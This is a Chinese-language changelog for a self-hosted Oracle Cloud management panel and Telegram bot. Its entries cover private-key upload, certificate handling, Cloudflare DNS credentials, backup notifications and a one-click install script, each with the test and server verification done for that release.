- 云账户页已配置账号可直接补传私钥：已配置账号列表新增私钥状态列（已就位/缺失，需上传）与上传私钥控件，文件写到该账号配置里的 key_file 路径（600 权限），多账号共用同一私钥时传一次就全好了；私钥已就位时可替换（替换前会确认）
- 新增接口 POST /api/profiles/{profile}/key：内容必须是私钥文件（超 16KB 拒绝），路径必须在 home 下；GET /api/profiles 列表新增 key_file 与 key_ready 字段

**验证**：全量测试 2536 个全过（新增 tests/test_web_oci_profiles.py 8 个，覆盖列表私钥状态、补传成功与 600 权限、非私钥/超大/越出 home/未知账号/未登录的拒绝）。.101 真机验证：面板重启后云账户页三账号均显示私钥缺失，补传接口实测可用，私钥就位后云报告恢复正常。

## [1.37.1] - 2026-11-24
- 修复重跑一键安装误删机器人服务：更新模式下判断 Token 的 grep 用了 BRE 不支持的 `.+`，永远匹配不到，导致每次重跑都判定“没 Token”而停掉并删除机器人单元；改成 BRE 能用的 `.`，且 env 文件丢失但机器人单元还在时保留机器人
- 修复重跑安装后面板仍跑旧代码：写 systemd 单元后用 `systemctl enable --now`，对已在跑的服务不重启，旧进程一直加载旧代码（/accounts 404 就是这么来的）；改成 enable + restart，更新后服务真正重启

**验证**：全量测试 2528 个全过（新增 tests/test_install_script.py 3 个，覆盖 Token 判断正则的 BRE 安全、单元写入用 restart、env 丢失时保留机器人）。.101 真机验证：重跑修复版一键安装，机器人单元恢复，面板进程重启后 /accounts 正常、证书页正确读出 certbot 证书。

## [1.37.0] - 2026-11-24
- 证书管理页现在能读 install.sh 装的证书：状态接口按 acme.sh → certbot → lego → nginx（ssl_certificate 指向的文件）的顺序找证书，响应里新增 source 字段标明来源；nginx 来源的域名从路径或证书 CN 推导。续期仍只走 acme.sh，certbot/lego 来源的证书页面会提示由其自动续期、面板不做续期
- acme.sh 扫描跳过 ca.cer（中间证书），只读叶子证书；ECC 证书目录 `<domain>_ecc` 的域名不再带 _ecc 后缀显示，`?domain=` 也能找到 _ecc 目录里的证书
- 一键安装保证最新版：install.sh 新增共用函数 update_code，安装（已有代码时）与 upgrade 子命令都走它——先 git pull，快进失败时改用 fetch + reset 强制同步到最新版，两条路都失败直接停住报错，绝不再静默用旧代码继续装；装完与升完都打印版本号
- 一键安装全程无交互：nginx 仓库密钥写入加 `--batch --yes`，密钥环文件已存在时直接覆盖，不再弹 Overwrite 提问把安装挂起（之前重跑安装会在这一步停住，代码根本没更新到）
- README 的 Token 教程补一条警告：同一个 Token 只在一台机器上跑一个机器人，两台机器共用 Token 会互相抢消息

**验证**：全量测试 2525 个全过（新增 tests/test_phase5e_cert.py 9 个，覆盖 certbot/lego/nginx 回退、域名参数、来源优先级、续期仍只走 acme.sh、ECC 目录跳过中间证书；tests/test_install_script.py 4 个，覆盖 update_code 回退与报错、安装与升级共用、装完打印版本、密钥环写入非交互）。.160 真机验证：证书状态来源仍为 acme.sh，域名去掉 _ecc 后缀、有效期改显示叶子证书（2027-02-21）；.101 上关闭标准输入完整重跑一键安装，全程无提问、结束时版本为 v1.37.0，证书页正确读出 certbot 证书。

## [1.36.0] - 2026-11-24
- 网页版新增云账户页（/accounts）：添加租户与机器人 /uploadapi 同步——粘贴 config 文本或上传 config 文件自动解析（支持 R-Bot 格式、一次多个账号），已存在的账号自动过滤跳过；私钥文件（.pem）在确认步骤直接上传（内容校验必须是私钥、600 权限保存、路径强制在 home 下），不经过 Telegram；配置里的 [cloudflare] 段一并保存；compartment 环境变量自动补写；新账号重启机器人与面板后生效
- 解析→确认两步流程：解析返回 pending_id（10 分钟有效、一次性），确认时才写配置；响应里不回显 OCID、指纹与 Cloudflare 凭据值
- README 教程补充：找不到自己的机器人时可直接开 t.me/<用户名>

**验证**：全量测试 2512 个全过（新增 tests/test_web_oci_profiles.py 21 个，覆盖解析/过滤/R-Bot 格式/云凭据不回显/pem 上传与校验/路径防穿越/一次性确认/未登录拒绝）。.160 真机验证 13/13 通过：/accounts 页、解析、提交假账号（配置 + 600 权限 pem + env 变量均写入）后完整还原，配置与 env 字节一致。

## [1.35.5] - 2026-11-24

### 文档
- README 补上 OCI API 密钥详细教程（中英双语）：config 文本与私钥分两条路（config 发给自己的机器人私聊 /uploadapi，私钥 scp 到服务器、不走 Telegram）；密钥对生成、公钥上传控制台、tenancy/user OCID 位置、config 格式（key_file 任意 /root 下路径均可，`oci setup config` 默认的 `~/.oci/oci_api_key.pem` 不用挪）、多账号与 R-Bot 格式、怎么找到自己的机器人、旧 `~/.oci/config` 只作回退、验证方法；install.sh 头注释同步

### 验证
- 全量测试 2491 个全过（仅文档与注释改动，无代码行为变化）

## [1.35.4] - 2026-11-24

### 文档
- README 补上 Telegram 机器人 Token 详细教程（中英双语）：Token 与机器人 ID、用户 ID 的区别；新建机器人（/newbot）与已有机器人找回 Token（/token）两条路；Token 泄露后在 @BotFather 里 Revoke 重生；install.sh 头注释同步

### 验证
- 全量测试 2491 个全过（仅文档与注释改动，无代码行为变化）

## [1.35.3] - 2026-11-24

### 变更
- 登录页统计代码换回 Microsoft Clarity（MBOT_CLARITY_ID 环境变量配置，未配置不加载；Clicky 代码与 MBOT_CLICKY_ID 移除）

### 验证
- 全量测试 2491 个全过（2 个登录页统计测试随之更换：Clarity 加载/未配置两种情况）
- 真机验证：部署到 .160 后重启面板，登录页 HTML 含 Clarity 脚本、无 Clicky

## [1.35.2] - 2026-11-24

### 新增
- 备份创建完成发 Bark 通知（用户要求 2026-11-24：创建和恢复都要 Bark 通知；之前备份创建只回 Telegram“创建中”，完成后没有任何通知）：新模块 `tgbot/backup_watch.py`——创建成功后起 daemon 线程轮询备份状态（`oci/boot_backup.py` 新增 `wait_for_backup_available`，30 秒一查，最长 30 分钟），到 AVAILABLE 后用 notify_dual 发 Telegram + Bark 双通道通知“💾 备份已完成”；失败（FAULTY 等终态）发“备份失败”，超时发“备份超时”，轮询异常发“备份状态未知”。机器人端三处创建点（菜单 7、实例详情“引导卷备份”、满额删最旧再建）与网页端创建接口（POST /api/instances/{id}/boot-backups）共用；token/chat_id/备份 id 缺失时不启动线程。恢复的通知本来就有（notify_dual 双通道），本次实测 Bark 通道正常（测试推送成功）

### 验证
- 全量测试 2491 个全过（v1.35.2 新增 13 个：轮询辅助 5 个——立即可用、CREATING/REQUEST_RECEIVED 后可用、FAULTY 终态、超时；通知线程 8 个——成功/失败/超时/异常四种通知文案、缺 token/chat_id/备份 id 不启动、daemon 线程启动；另有 8 个既有创建测试改成 mock watcher 并断言 watcher 被调用）
- 真机验证：部署到 .160 后重启机器人与面板，服务正常、日志无报错；Bark 通道已用生产代码实测推送成功

## [1.35.1] - 2026-11-24

### 变更
- “没有可用备份”提示改清楚（用户要求 2026-11-24：删旧盘后机器人说实例没可用备份，用户以为备份被删了）：原地恢复只列当前启动盘的备份，换盘前旧盘的备份不列出来，容易误会。机器人端：当前盘没可用备份时，顺手查一下账号里其他盘的可用备份，有就附上“注：账号里还有 N 个其他启动盘的可用备份（比如换盘前旧盘的备份），删盘不会删备份；原地恢复只列当前启动盘的备份，旧备份可从备份页恢复成新实例”；查不到也不影响主提示。网页端同步：GET /api/instances/{id}/boot-backups 在当前盘无备份时返回 other_available_count，恢复弹窗用同一句提示

### 验证
- v1.35.1 新增 4 个测试：机器人端有旧备份时提示含注、查旧备份失败时主提示不受影响；网页端空备份返回 other_available_count、查失败时为 0

## [1.35.0] - 2026-11-24

### 变更
- 引导卷恢复成功后自动删除旧启动盘，不留旧盘占额度（用户要求 2026-11-24）：`swap_boot_volume` 在换盘成功、实例回到换盘前状态后，自动删除换下来的旧盘（OCI 拒绝删除仍在用的盘，万一旧盘还挂着只会报错，不会误删）；删除失败不影响恢复结果，返回里标记 `old_volume_deleted=False`，机器人与网页端的成功消息里警告用户手动删除。机器人端选择页、确认页（流程加第 ⑤ 步“删除旧启动盘”）与网页端实例页提示文案同步更新；成功消息的旧盘行改成“已删除，额度已释放”/“自动删除失败，请手动删除”

### 验证
- 全量测试 2474 个全过（新增 3 个：换盘成功路径断言删旧盘命令（删旧盘不删新盘、带 --force、在换盘之后）与 `old_volume_deleted=True`、删盘失败恢复仍成功且标记 False、机器人与网页端删盘失败警告文案；另有 4 个既有测试随行为更新：成功路径进度步数 2→3、机器人与网页端成功消息断言改成“已删除，额度已释放”）
- 真机验证：部署到 .160 后重启机器人与面板，服务正常、日志无报错；真实换盘验证需用户下次恢复时实测（旧盘应自动删除，额度同步释放）

## [1.34.0] - 2026-11-24

### 新增
- 每聊天只留一个活动选择框（用户要求 2026-11-24：聊天里不要堆一堆旧菜单，点完删掉多余的选择框）：新模块 `tgbot/menu_tracker.py` 统一管理——带 inline 键盘的消息是选择框，发新选择框时先删掉旧的；不带键盘的结果消息发出时，选择框已完成使命，一并删掉，只留结果；点按钮后先发新消息再删被点的那条（回复要先发，删了就没法回复它）；同一回调里多次回复时，只有第一次走回复，之后改走 `bot.send_message`（被点的消息已删，回复它会报 Bad Request）；删除失败（消息已删 / 超 48 小时 / 无权限）只记日志，不影响主流程
- 三个 handler 模块的 `_reply`（共 511 处调用点）统一改成 `menu_tracker.reply` 的薄包装（补一个 `context` 参数）；`/start`、`/oracle`、`/instances` 三个命令入口也走同一套跟踪；`x` 取消回调把消息编辑成“已取消”后清空跟踪；提示清理时同步清掉已删提示的选择框跟踪

### 变更
- 开机表单“取消自定义输入”：以前只编辑提示说“表单未变”（旧表单还在）；现在提示发出时旧表单已被选择框清理删掉，取消改成重发表单继续填（与输入完成后的做法一致），提示消息由 `_reply` 的清理删掉

### 验证
- 全量测试 2471 个全过（新增 `tests/test_menu_tracker.py` 10 个：回调发选择框删被点消息并跟踪新的、删之前跟踪的旧选择框、发结果删选择框并清空跟踪、同一回调第二次回复走 `send_message`、命令发选择框/结果的跟踪、删除失败不影响回复、无消息无 chat 返回 None、forget/delete_live_menu 的 except 行为；另有 16 个既有测试随行为更新：双回复流程改查合并通道、表单取消改断言重发表单、监控开关第二次点按用新回调模拟、`_reply` 直接调用补 context 参数；11 个测试文件的 `make_context` 脚手架补齐 `bot.send_message`/`bot.delete_message` 两个 AsyncMock）
- 真机验证：部署到 .160 后重启机器人，服务正常、日志无报错；点按清理效果需用户在手机上实测确认（实例详情 → 引导卷恢复 → 备份列表，聊天里应只剩当前这一个选择框）

## [1.33.0] - 2026-11-24

### 变更
- 登录页统计从 Microsoft Clarity 换成 Clicky（用户要求 2026-11-24）：配置了 `MBOT_CLICKY_ID` 时加载 Clicky 跟踪脚本（`static.getclicky.com/js`，带站点 ID）与页脚徽章链接；未配置时不加载，公开仓库不硬编码任何站点 ID；Clarity 代码与 `MBOT_CLARITY_ID` 已全部移除（仍只加登录页，未扩到全站）

### 验证
- 全量测试 2461 个全过（登录页统计两项测试改成 Clicky：已配置时脚本 + 徽章在位且无 Clarity，未配置时两者都不加载）
- 真机验证：部署到 .160 后登录页 HTML 含 Clicky 脚本与徽章、无 Clarity；浏览器端到端未能完成——Clicky 的静态域名在 Cloudflare 后面，对机房 IP 返回 403 拦截页（我方所有出口都是 Oracle 机房 IP），真实访客（住宅/手机 IP）不受影响，用户可在手机浏览器打开登录页后在 Clicky 后台看到访问记录

## [1.32.0] - 2026-11-24

### 新增
- 域名自动绑定：有域名时发证前先校验解析，没解析到本机且有 Cloudflare 凭据就自动建/改 A 记录指到本机（DNS-only，不开代理——代理会挡 http-01 验证），再等解析生效（最多 60 秒）；凭据优先级：环境变量 > `~/oci_config` 的 `[cloudflare]` 段（`load_cf_credentials`，与 cfdns 共用）；没凭据或绑定失败时只警告，发证失败会回落自签，安装不中断
- 安装后自检：首次安装跑完健康检查后自动跑四项验证并打印结果——证书（Let's Encrypt 颁发者 + 有效期内 + 域名匹配，自签时只验握手）、登录页（公网地址返回 200，LE 证书严格校验链）、真实登录（admin + 安装密码调登录接口，要 200 且拿到会话 cookie）、http 跳转（域名 + 证书成功时 http 应 301 跳 https）；http-01 发证成功时附注外网 80 端口已证明可达

### 验证
- 全量测试 2461 个全过（新增 4 个：CF 凭据加载 1 个、域名自动绑定 1 个、安装后自检 1 个、安装流程调用自检 1 个）
- 真机验证：.129 上删 DNS 记录 + 卸载 + 重装，自动绑定与自检全程实测通过（见下方 v1.32.0 安装验证记录）

## [1.31.0] - 2026-11-24

### 新增
- 安装脚本自动识别本机防火墙类型：ufw / firewalld / nftables / iptables，哪个在跑就用哪个放行 SSH + 80 + 443 + 9527；都没在跑时优先启用 ufw，否则跳过（端口默认就是通的）；nft/iptables 规则插到链首（drop 前面），并提醒重启会丢、建议改用 ufw 或 firewalld 管理
- OCI 实例安装时经 API 自动放行云端安全列表：读实例元数据确认是 OCI 后，用 OCI CLI 给主网卡所在子网的安全列表（挂了 NSG 时改加 NSG 规则）补 80/443/9527 的入站规则；认证优先用已有的 OCI 配置文件，没有时试实例主体；已放行（包括全协议规则）时跳过不重复加；任何一步失败都只警告 + 打印手动操作步骤，安装不中断
- 机器人 Token 可留空：安装时不填 Token 则只装面板，不建机器人服务（面板登录、实例管理都能正常用，只是没有 Telegram 登录码与机器人菜单）；以后想加机器人，在环境文件里填好 Token 与用户 ID 后重跑安装即可；管理命令（start/stop/restart/status/log/upgrade）只操作实际存在的服务
- 9527 被别的服务占了时不再硬挡：防火墙与云端安全列表都不放行它（反代绑不上，放行只会把别人的服务暴露出去）；setup_nginx 里有域名且 443 空闲时只警告、面板走 443，否则才报错退出（.129 实测：R-Bot 客户端占着 9527）

### 修复
- certbot 域名证书路径改用 `certonly --webroot`：之前用 `certbot --nginx`（改 nginx 配置 + 重载），443 被 xray 占了时重载失败、证发了也白发；现在 certbot 只发证，443 的 vhost 由安装脚本自己写，443 被占时面板改走 9527（与 cfdns 路径一致）；续期挂 deploy hook（续了新证后重载 nginx），80 端口保留验证入口供续期用

### 验证
- 全量测试 2457 个全过（新增 7 个：防火墙识别 1 个、防火墙后端 1 个、OCI 云端放行 1 个、规则补齐逻辑 1 个、Token 可选 1 个、certbot webroot 回落 1 个、9527 被占用时跳过 1 个；另有 5 个旧测试随改名更新）
- 规则补齐逻辑单独跑了 6 个用例全过（全协议规则视为已放行、TCP 端口范围覆盖、NSG 增量规则带 direction、EGRESS 规则不算放行、空规则全补）
- 真机验证：.101 上跑完整安装（域名 + Let's Encrypt 证书），见下方 v1.31.0 安装验证记录

## [1.30.0] - 2026-11-24

### 新增
- OCI 配置文件可放 Cloudflare 凭据：`~/oci_config`（即 `/root/oci_config`）里加 `[cloudflare]` 段（`cf_token`，或 `cf_key`/`cf_account_key` + `cf_email`），机器人 `/domain` 与面板 DNS 页会用它；凭据优先级：机器人/面板里保存的 > OCI 配置 `[cloudflare]` 段 > 环境变量；凭据管理页来源文案同步显示
- `/uploadapi` 与 `/oci` 导入时保留 `[cloudflare]` 段：R-Bot 格式配置里如有该段，确认后一并追加到配置文件（已有该段时不覆盖；只有该段、没有新 profile 时也可单独确认保存；凭据值绝不在聊天里回显）
- 安装时 cfdns 凭据先读 OCI 配置：`cfdns` 验证方式下，凭据优先级是环境变量 > `~/oci_config` 的 `[cloudflare]` 段 > 交互输入；Key + 邮箱组合也会写进 `/etc/lego/env`（之前只支持 Token）
- nginx 从 nginx.org 官方仓库装最新版：安装脚本加官方仓库（stable 分支，仓库 URL 按系统自动区分 debian/ubuntu），不再用发行版自带的旧版；密钥放专用 keyring + `signed-by`（只信任 nginx.org 的包），apt pinning 900 保证以后升级也走官方仓库；仓库加不上时回落发行版版本，安装不中断；装完把实际版本号打出来
- 安装 nginx 时保留已有配置：`apt-get install` 加 `--force-confold`，机器上已有改过的 nginx 配置时不覆盖（新装时没影响）

### 验证
- 全量测试 2450 个全过（新增 29 个：OCI 配置 CF 来源 9 个、[cloudflare] 段解析与保存 12 个、install.sh 静态测试 4 个、DNS 凭据接口 2 个、凭据管理页文案 2 个）
- 真机验证（.160）：部署后机器人 `/domain` 正常（凭据仍走环境变量，来源显示正确）；OCI 配置 CF 来源与段保存走生产代码路径验证通过
- nginx 官方仓库与 IP 证书真实签发留待用户在 .101 上安装测试验证

## [1.29.0] - 2026-11-24

### 新增
- 无域名自动申请 Let's Encrypt IP 证书：安装时不填域名，改用服务器公网 IP 申请证书（lego v5.7.0，`shortlived`，有效期 160 小时约 6 天），面板 `https://IP:9527` 不再报证书警告；验证走 http-01（nginx 80 端口 serve webroot），申请失败时回落自签证书，安装不中断
- IP 证书自动续期：续期脚本 + cron 每 2 天凌晨 3 点跑一次（lego v5 里 `run` 兼续期，短效证书默认剩一半寿命时续；deploy hook 在证书更新后重载 nginx）；80 端口验证 vhost 保留，续期不用停 nginx
- 有域名新增 `cfdns` 验证方式：安装时选 `http`（80 端口验证，默认，certbot，老路不变）或 `cfdns`（Cloudflare DNS-01，lego，需 CF API Token，Zone:DNS:Edit + Zone:Zone:Read 权限；验证不占端口；Token 只存 `/etc/lego/env`，600 权限，续期也用它）
- 域名面板 443 被占时改走 9527：cfdns 发证后若 443 已被 xray 之类服务占了，面板改监听 9527（证书照样有效），安装完成提示给带端口的地址，不误导

### 修复
- 健康检查不再只查端口在听：443 可能被 xray 占着，只查端口会误报正常；现查 nginx 进程占着 9527 或 443 才算反代起来了（此前域名部署下健康检查还会对 9527 误报）
- UFW 改成始终放行 80 端口：IP 证书 http-01 验证（申请与续期）都要用 80，不能只在有域名时放行

### 验证
- 全量测试 2421 个全过（install.sh 静态测试新增 8 个：lego 版本与架构、IP 证书 shortlived/webroot、cfdns 提问与 Token、续期自动化、IP nginx 配置、UFW 放行 80、443 回落、健康检查）
- lego v5.7.0 真实二进制已核实：`--profile`、`--http.webroot`、`--dns cloudflare`、`--deploy-hook` 均在；不带 `--email` 也能在 LE staging 注册账号（lego 用 `noemail@example.com` 占位）；IP 证书真实签发留待用户在 .101 上安装测试验证

## [1.28.1] - 2026-11-24

### 修复
- 文档里的 OCI 配置路径跟上 v1.28.0：安装脚本（头部说明与安装完成提示）与 README（中英两节的准备清单与手动安装说明）里的 `~/.oci/` 改成 `/root/` 下（配置 `~/oci_config`，私钥 `/root/xxx.pem`）；`oci setup config` 生成的旧路径 `~/.oci/config` 仍可读、首次用 `/uploadapi` 导入时自动迁移，现已在文档里写明
- 认证失败提示里的配置路径同步改成 `~/oci_config`

### 验证
- 全量测试 2413 个全过

## [1.28.0] - 2026-11-24

### 新增
- OCI 配置改放 root 家目录：机器人管理的 OCI 配置文件从 `~/.oci/config` 改成 `~/oci_config`（部署为 root 时即 `/root/oci_config`），与 R-Bot 的放置习惯一致；旧部署首次通过机器人上传配置时，旧文件内容自动迁移过去（旧文件保留作备份），CLI 调用在迁移前自动回退读旧文件，不断线
- /oci 与 /uploadapi 支持 R-Bot 格式：整份 client_config 里 `oci=begin` … `oci=end` 块可一次放多个 `[PROFILE]`，一次全部导入；块外的 username/password/azure 等内容忽略不解析
- key_file 归一化：已在 root 家目录下的绝对路径保留原样（如 `/root/1.pem`）；其余一律改成 `/root/<PROFILE>.pem`；原 key_file 已在服务器上的，写入后自动复制到新路径（600 权限），否则提示 scp
- 新账号导入后自动可用：写入配置的同时往 env 文件里加 `MBOT_COMPARTMENT_<PROFILE>`（值取该 profile 的 tenancy OCID，即根 compartment），重启机器人后新账号直接出现在切换菜单里；账号表改为动态生成（`MBOT_COMPARTMENT_*` 环境变量注册，region 从配置文件读），机器人端与网页端同步
- 同主区多账号显示名区分：多个账号同在新加坡时，第一个保持“新加坡”，后面的加“·profile”后缀（如“新加坡·sg1”），否则切换菜单里分不清；机器人端与网页端同步
- OCI 配置路径统一解析（`oci/client.py` 的 `resolve_oci_config_path`）：`MBOT_OCI_CONFIG_FILE` > `OCI_CLI_CONFIG_FILE` > `~/oci_config` > `~/.oci/config`，每次 CLI 调用经环境变量传给子进程

### 修复
- `profile_exists_in_config` 查不到 `[DEFAULT]` 段：configparser 默认把 DEFAULT 当特殊段，`has_section("DEFAULT")` 永远返回 False，现用换名的 default_section 修复

### 验证
- 全量测试 2413 个全过（含新增的路径解析、迁移、R-Bot 格式解析、key 归一化与复制、多 profile 导入、动态账号表、同区显示名区分测试）
- 真机验证（.160 上跑）：现有 4 个 profile 从 `~/.oci/config` 迁移到 `~/oci_config`，内容逐项核对一致；机器人与面板重启后实例列表正常；用一份 R-Bot 格式配置一次导入两个测试账号，确认页、写入、账号切换变量与切换菜单显示（“新加坡·sg1 / 新加坡·sg2”）均正常，验证后已按用户要求撤掉测试账号（用户确认那是很久以前的旧配置，他只有 3 个账号），其余 profile 逐项核对无变化

## [1.27.0] - 2026-11-24

### 新增
- /domain 记录管理（机器人端）：记录列表加“➕ 添加记录”和“🗑️ 删除记录”按钮，此前机器人端只能看记录，不能增删
- 添加记录：选类型（A/AAAA/CNAME/TXT/MX）→ 输入名称（www 或 @ 根域名）→ 输入内容（按类型校验：A 必须是 IPv4、AAAA 必须是 IPv6、CNAME/MX 必须是域名，格式不对可重发）→ 确认页（显示 Zone/类型/名称/内容，TTL 自动、代理关闭）→ 创建；创建后自动刷新记录列表
- 删除记录：选一条记录 → 确认页显示完整记录内容（删除立即生效、不可恢复）→ 确认删除；删除后自动刷新记录列表；记录按下标取自机器人存下的当前 Zone 列表，过期时提示刷新
- 手机端导航抽屉（面板）：此前 ≤900px 宽的屏幕上侧边栏被 `display: none` 整个藏掉，手机上 DNS 管理、配额、任务管理等页面完全没有入口；现在顶栏加汉堡按钮，侧边栏收进左侧抽屉（点按钮打开，点遮罩/导航链接/ESC 关闭），桌面端侧边栏常驻不变

### 修复
- 删掉本地 web/data/tasks.json 里的过期测试任务残留（08:00 一次测试运行留下的假抢机任务），它会让 test_tasks_api_empty_list 单独运行时失败；该文件是运行时生成的，不进仓库

### 验证
- 全量测试 2357 个全过（含新增的记录名/内容校验、添加与删除全流程、手机导航抽屉渲染与样式测试）
- 真机验证（.160 上跑，16/16 通过）：机器人端 CF 客户端真实建一条 TXT 测试记录（mbot-verify-127）再删掉，前后列表确认出现/消失；面板 DNS 接口同样真实增删一条测试记录；概览页含汉堡按钮与抽屉遮罩，CSS 不再藏侧边栏
- 手机视口实测（390×844，真实浏览器经 SOCKS 代理登录）：抽屉默认关闭（left -252），点汉堡后打开（left 0，DNS 管理可见），点 DNS 管理进 /dns 页，添加记录按钮在

## [1.26.0] - 2026-11-24

### 新增
- Cloudflare 凭据管理（机器人 + 面板同步）：/domain 未配置凭据时不再只报错误，给出“手动添加凭据”和“从服务器提取”两个按钮；Zone 列表键盘加“⚙️ 凭据管理”入口
- 手动添加：API Token（推荐，一步输入）或 Global API Key + 邮箱（两步输入）；保存前先调 Cloudflare API 校验（列 Zone），校验通过才保存，不通过不保存；用户发的含凭据消息机器人会尽力删除，不留明文；凭据值绝不回显、不写日志
- 从服务器提取：选一台运行中、有公网 IP 的实例，机器人/面板经 SSH 只读它上面的证书脚本（1.sh）里的 CF_Key / CF_Email 两行，提取到后先校验，通过才保存
- 凭据管理页：显示当前凭据来源（机器人/面板里保存的 / 服务器环境变量里的）、认证方式与脱敏后的邮箱；可更换凭据、删除已保存的凭据文件（只删文件，不动环境变量）
- 新模块 tgbot/cf_config.py：凭据存 tgbot/data/cloudflare.json（0600 权限，原子写入），配置文件优先、环境变量兜底；clouds/cloudflare.py 本身不改（只接受环境变量或显式参数），新模块读出凭据后显式传参构造客户端
- 面板 DNS 页加凭据卡片：状态显示、手动添加表单（Token / Key+邮箱切换）、从服务器提取（实例下拉 + 提取按钮）、删除已保存凭据；新接口 GET/POST/DELETE /api/dns/credentials 与 POST /api/dns/credentials/extract

### 验证
- 全量测试 2322 个全过（含新增的凭据文件存取/优先级/提取解析/校验、机器人添加与提取流程、网页凭据接口测试）
- 真机验证：面板提取接口从新加坡生产机（.139）的 1.sh 真实提取，校验通过（6 个 Zone）并保存；验证后删除文件配置，恢复环境变量来源

## [1.25.0] - 2026-11-24

### 新增
- Telegram 一键登录链接：发验证码时消息里同时带一条“点这里直接登录”链接（/login?token=...），点开即登录，不用再手动输 6 位码；链接一次性、5 分钟过期，token 32 字节随机，比 6 位数字码更难猜
- 新接口 POST /api/auth/telegram/magic-login：消费一键登录 token，正确则建立会话；新存储 web/auth.py 的 MagicLoginStore（一次性、过期失效、发码失败时随验证码一起作废）；新配置 MBOT_PANEL_URL（面板公网地址，拼链接用；未配置时用请求 Host 拼）
- 登录码双通道：发码时如 Bark 已配置且开启，验证码与一键登录链接同步推一条加密 Bark，Telegram 与 Bark 任一渠道收到都能进；Bark 推送失败或异常不影响登录
- 验证码框加 autocomplete="one-time-code"，Telegram 表单去掉 autocomplete="off"：手机浏览器现在能在键盘上方提示短信/邮件里收到的一次性验证码，点一下自动填入（注意：Telegram 消息里的码不在手机系统的自动填充来源里，Telegram 场景请用上面的一键登录链接）

### 验证
- 全量测试 2237 个全过（含新增的一键登录 token 存储、发码链接、magic-login 接口、登录页自动填充标记测试）

## [1.24.0] - 2026-11-24

### 新增
- 实例 CPU 型号显示：列表卡片与详情弹窗在 Shape 下加“CPU 型号”行（如 AMD EPYC 7J13、AMD EPYC 7742、Ampere Altra），机器人实例详情同步加该行；OCI API 不返回宿主机型号，型号经 SSH 读实例 /proc/cpuinfo（A1 兜底 lscpu）取得
- 新模块 tgbot/cpu_model.py：型号解析（取短型号）、持久缓存（tgbot/data/cpu_models.json，型号终身不变、查到一次不再重复 SSH）、实例终止时自动清缓存
- 列表后台自动检测：打开列表后，未缓存型号的运行中实例在后台自动检测，下次刷新即显示；详情弹窗加“🔄 重新检测 CPU”按钮（强制重测），接口 POST /api/instances/{id}/cpu-model

### 验证
- 全量测试 2223 个全过（含新增的 CPU 型号解析/缓存/获取、Web API、详情文案测试）

## [1.23.0] - 2026-11-24

### 新增
- 登录页换成 Uiverse 开源设计（Form by iZOXVL，MIT 许可）：蓝紫渐变卡片 + 下划线浮动标签，纯 CSS 复刻，不引入 Tailwind；密码登录、Telegram 验证码登录、图形验证码、锁定倒计时、Clarity 统计全部保留
- 记住我：登录页勾选后服务端会话与 cookie 同时延长到 30 天（默认 12 小时不变）；配置项 REMEMBER_ME_DAYS（web/config.py）
- 忘记密码入口：点击提示用 Telegram 机器人 /raninfo 命令重置面板密码（面板无自助找回）

### 改进
- 登录页去掉旧版左右分栏与终端装饰，改居中单卡片；功能文案按面板实际改编（用户名登录、默认凭据提示保留）；移动端卡片内边距缩小

### 验证
- 全量测试 2185 个全过（含新增的记住我 cookie/会话有效期、登录页新设计元素测试）

## [1.22.0] - 2026-11-24

### 新增
- 开机确认页 CPU 选项（E2 规格，放在“开始抢机”上面）：只抢 7J13 / 什么 CPU 都可以，当前选中带 ✅，点选后摘要就地刷新；摘要里目标 CPU 行始终显示（以前只在选了 7J13 时才显示）；A1 不筛 CPU，不显示该行

### 改进
- 任务列表（菜单 21）显示在抢什么机器（规格 + 区域 + 实例名），取消按钮同理；不再显示 g1（grab, running, …）这类内部编号与英文类型；抢机启动消息也显示机器说明，不再只给任务 ID；网页版任务页第一列同步改成任务说明
- 实例列表彻底隐藏已终止的实例（机器人端；网页版此前已隐藏），标题总数只计可显示的；全是已终止时提示“没有可显示的实例（已终止的实例已隐藏）”

### 修复
- 看门狗重开文案修正：新版已装、只是 cron 被摘时重新开启，action 从“upgraded”改成“enabled”，机器人与网页端不再误报“已升级到自动识别端口版”，改报“已重新开启”（.121 真机验证挖出）

### 验证
- 全量测试 2181 个全过（含新增的 CPU 选项 / 任务 label / 已终止隐藏 / 看门狗重开文案测试）

## [1.21.0] - 2026-11-24

### 新增
- 菜单 19（本月流量）流量看门狗开关（机器人端 + 网页版）：每台主机可开可关；开启 = 安装看门狗脚本 + 挂 cron（每 10 分钟 check）+ 跑 test；关闭 = 摘 cron + 解除熔断；菜单 19 每台加看门狗状态行（已开启/未开启 + 阻断/限速模式）
- 看门狗模板脚本 scripts/oracle_traffic_guard.py：SSH 端口自动识别（sshd 实际监听端口 > sshd_config > 22），不再写死；Bark Key 不再硬编码进脚本，改读 /root/.traffic_guard_bark（600）或 BARK_KEY / BARK_ENC_KEY / BARK_SERVER 环境变量；已装旧版脚本的机器点开启时自动从旧脚本提取 Key 沿用（提不出时才用机器人 Bark 配置）
- 网页版实例详情加“流量看门狗”行与开关（GET / POST /api/instances/{id}/watchdog）

### 验证
- 全量测试 2153 个全过（含模板脚本、安装编排、机器人回调、网页 API 的新测试）；首尔测试机 probe 识别通过（未安装状态正确识别）；.121 真机验证：升级后状态（新版脚本 + Bark 配置 + cron）已就位、禁用（摘 cron）、网页重开、手动 check、15:00 定时 check 触发 state 更新均通过（熔断 trip 未在生产机上测）

## [1.20.0] - 2026-11-24

### 新增
- 一键安装脚本 install.sh（用户要求 2026-11-24，照 R-Bot 模板改编）：Debian / Ubuntu，root 运行一条命令装好面板 + 机器人 + nginx 反代 + UFW；首次运行是安装，再次运行是更新并重启；管理子命令 start / stop / restart / status / log / upgrade / uninstall
- 安装配置两种方式：交互提问（Token、用户 ID、面板密码、域名），或非交互环境变量 MBOT_INSTALL_TOKEN / MBOT_INSTALL_USER_ID / MBOT_INSTALL_PASSWORD / MBOT_INSTALL_DOMAIN；密码留空自动生成 16 位随机密码，只显示一次并存 /root/.mbot-admin-password（600）
- 域名自动申请 Let's Encrypt 证书（certbot --nginx），失败回落自签证书（面板走 https://IP:9527），回落时面板地址给 IP 而不是域名
- 面板只绑回环内部端口（127.0.0.1:18001），nginx 对外反代（有域名 443，没域名 9527 ssl）；内部与对外端口必须不同，否则 uvicorn 绑不上
- UFW 开启前先放行当前 SSH 端口（sshd 实际监听端口 > sshd_config > 22），不会把自己锁在外面；9527 始终放行（域名回落时也要用）
- 清理 Oracle 云镜像自带的 iptables REJECT 规则：它挡在 UFW 链前面，会把面板端口挡住（外网 No route to host，本机正常）；UFW 开启后删掉它，实时链与 /etc/iptables/rules.v4 各删一次，文件先备份
